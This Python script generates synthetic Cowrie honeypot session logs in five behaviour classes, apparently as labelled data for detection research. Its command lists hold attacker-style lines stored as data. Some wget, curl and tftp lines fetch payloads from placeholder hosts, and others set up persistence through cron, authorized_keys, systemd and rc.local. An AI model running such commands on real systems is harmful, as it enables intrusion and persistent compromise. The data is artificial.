"""Generate 1,500 realistic synthetic Cowrie-format SSH/Telnet sessions across 5 behaviour classes."""
from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

CLASSES = [
    "brute_force",
    "post_auth_discovery",
    "download_attempt",
    "persistence_attempt",
    "benign_inconclusive",
]

RECON_CMDS = ["whoami", "uname -a", "id", "cat /etc/passwd", "lscpu", "ip a", "ps aux", "df -h"]
DOWNLOAD_CMDS = [
    "wget http://example.invalid/payload.sh -O /tmp/p.sh",
    "curl -s http://example.invalid/bot -o /tmp/b",
    "tftp -g -r mips.bin 198.51.100.42",
    "busybox wget http://example.invalid/arm7",
]
PERSIST_CMDS = [
    "echo '* * * * * /tmp/p.sh' >> /var/spool/cron/crontabs/root",
    "crontab -l; (crontab -l; echo '@reboot /tmp/.svc') | crontab -",
    "mkdir -p ~/.ssh && echo 'ssh-rsa AAAAB3...' >> ~/.ssh/authorized_keys",
    "systemctl enable /tmp/.hidden.service",
]
BENIGN_CMDS = ["uptime", "date", "echo ok", "ls -la", "pwd", "exit", "clear", "env"]


def _make_event(
    idx: int,
    session_id: str,
    ts: datetime,
    eventid: str,
    src_ip: str,
    extra: dict[str, Any] | None = None,
) -> dict[str, Any]:
    ev: dict[str, Any] = {
        "event_id": f"event_{idx:03d}",
        "eventid": eventid,
        "session": session_id,
        "timestamp": ts.isoformat().replace("+00:00", "Z"),
        "src_ip": src_ip,
    }
    if extra:
        ev.update(extra)
    return ev


def generate_session(session_num: int, label: str, rng: random.Random) -> dict[str, Any]:
    session_id = f"session_{session_num:04d}"
    src_ip = f"203.0.113.{rng.randint(1, 250)}"
    ts = datetime(2026, 12, 2, 10, 0, 0, tzinfo=timezone.utc) + timedelta(minutes=session_num * 3)
    events: list[dict[str, Any]] = []
    idx = 1

    events.append(_make_event(idx, session_id, ts, "cowrie.session.connect", src_ip))
    idx += 1

    if label == "brute_force":
        # Some brute-force bursts are shorter (6-14) or slower, overlapping slightly with benign lockouts
        n_fail = rng.randint(6, 60)
        for _ in range(n_fail):
            ts += timedelta(seconds=rng.uniform(0.3, 3.0))
            events.append(
                _make_event(
                    idx,
                    session_id,
                    ts,
                    "cowrie.login.failed",
                    src_ip,
                    {"username": rng.choice(["root", "admin", "ubuntu", "test"]), "password": "REDACTED"},
                )
            )
            idx += 1
        if rng.random() < 0.18:
            ts += timedelta(seconds=1.2)
            events.append(_make_event(idx, session_id, ts, "cowrie.login.success", src_ip))
            idx += 1
            if rng.random() < 0.4:
                ts += timedelta(seconds=1.5)
                events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": rng.choice(["uptime", "whoami", "exit"])}))
                idx += 1

    elif label == "post_auth_discovery":
        for _ in range(rng.randint(0, 8)):
            ts += timedelta(seconds=rng.uniform(0.8, 3.0))
            events.append(_make_event(idx, session_id, ts, "cowrie.login.failed", src_ip))
            idx += 1
        ts += timedelta(seconds=1.5)
        events.append(_make_event(idx, session_id, ts, "cowrie.login.success", src_ip))
        idx += 1
        # Occasionally short recon (1-2 commands) that overlaps with benign admin checks
        k_recon = 1 if rng.random() < 0.10 else rng.randint(3, 7)
        for cmd in rng.sample(RECON_CMDS, k=k_recon):
            ts += timedelta(seconds=rng.uniform(1.0, 5.0))
            events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": cmd}))
            idx += 1

    elif label == "download_attempt":
        for _ in range(rng.randint(0, 5)):
            ts += timedelta(seconds=rng.uniform(0.5, 2.5))
            events.append(_make_event(idx, session_id, ts, "cowrie.login.failed", src_ip))
            idx += 1
        ts += timedelta(seconds=1.2)
        events.append(_make_event(idx, session_id, ts, "cowrie.login.success", src_ip))
        idx += 1
        for cmd in rng.sample(RECON_CMDS, k=rng.randint(1, 3)):
            ts += timedelta(seconds=rng.uniform(1.0, 4.0))
            events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": cmd}))
            idx += 1
        # 6% chance of obfuscated/non-standard fetch command (no standard wget/curl token)
        if rng.random() < 0.06:
            ts += timedelta(seconds=2.0)
            events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": "python3 -c 'import urllib.request'"}))
            idx += 1
        else:
            for cmd in rng.sample(DOWNLOAD_CMDS, k=rng.randint(1, 3)):
                ts += timedelta(seconds=rng.uniform(1.5, 6.0))
                events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": cmd}))
                idx += 1

    elif label == "persistence_attempt":
        for _ in range(rng.randint(0, 4)):
            ts += timedelta(seconds=rng.uniform(0.8, 2.0))
            events.append(_make_event(idx, session_id, ts, "cowrie.login.failed", src_ip))
            idx += 1
        ts += timedelta(seconds=1.0)
        events.append(_make_event(idx, session_id, ts, "cowrie.login.success", src_ip))
        idx += 1
        if rng.random() < 0.7:
            for cmd in rng.sample(RECON_CMDS, k=rng.randint(1, 3)):
                ts += timedelta(seconds=rng.uniform(1.0, 3.5))
                events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": cmd}))
                idx += 1
        if rng.random() < 0.35:
            ts += timedelta(seconds=2.0)
            events.append(
                _make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": rng.choice(DOWNLOAD_CMDS)})
            )
            idx += 1
        # 5% chance of subtle persistence via rc.local (no cron/systemctl/authorized_keys token)
        if rng.random() < 0.05:
            ts += timedelta(seconds=2.0)
            events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": "echo '/tmp/p.sh' >> /etc/rc.local"}))
            idx += 1
        else:
            for cmd in rng.sample(PERSIST_CMDS, k=rng.randint(1, 2)):
                ts += timedelta(seconds=rng.uniform(1.5, 5.0))
                events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": cmd}))
                idx += 1

    else:  # benign_inconclusive
        if rng.random() < 0.45:
            for _ in range(rng.randint(1, 10)):
                ts += timedelta(seconds=rng.uniform(1.0, 7.0))
                events.append(_make_event(idx, session_id, ts, "cowrie.login.failed", src_ip))
                idx += 1
        else:
            ts += timedelta(seconds=1.5)
            events.append(_make_event(idx, session_id, ts, "cowrie.login.success", src_ip))
            idx += 1
            for cmd in rng.sample(BENIGN_CMDS, k=rng.randint(1, 4)):
                ts += timedelta(seconds=rng.uniform(2.0, 10.0))
                events.append(_make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": cmd}))
                idx += 1
            if rng.random() < 0.14:
                ts += timedelta(seconds=2.0)
                events.append(
                    _make_event(idx, session_id, ts, "cowrie.command.input", src_ip, {"input": rng.choice(["whoami", "id", "uname -a"])})
                )
                idx += 1

    ts += timedelta(seconds=rng.uniform(0.5, 3.0))
    events.append(_make_event(idx, session_id, ts, "cowrie.session.closed", src_ip))
    return {"session_id": session_id, "label": label, "events": events}


def generate_dataset(n_sessions: int = 1500, seed: int = 42) -> list[dict[str, Any]]:
    rng = random.Random(seed)
    per_class = n_sessions // len(CLASSES)
    sessions: list[dict[str, Any]] = []
    counter = 1
    for label in CLASSES:
        for _ in range(per_class):
            sessions.append(generate_session(counter, label, rng))
            counter += 1
    rng.shuffle(sessions)
    return sessions


def main() -> None:
    out_path = Path(__file__).parent / "synthetic_sessions.jsonl"
    sessions = generate_dataset(1500, seed=42)
    with out_path.open("w", encoding="utf-8") as f:
        for s in sessions:
            f.write(json.dumps(s) + "\n")
    print(f"Generated {len(sessions)} sessions -> {out_path}")


if __name__ == "__main__":
    main()
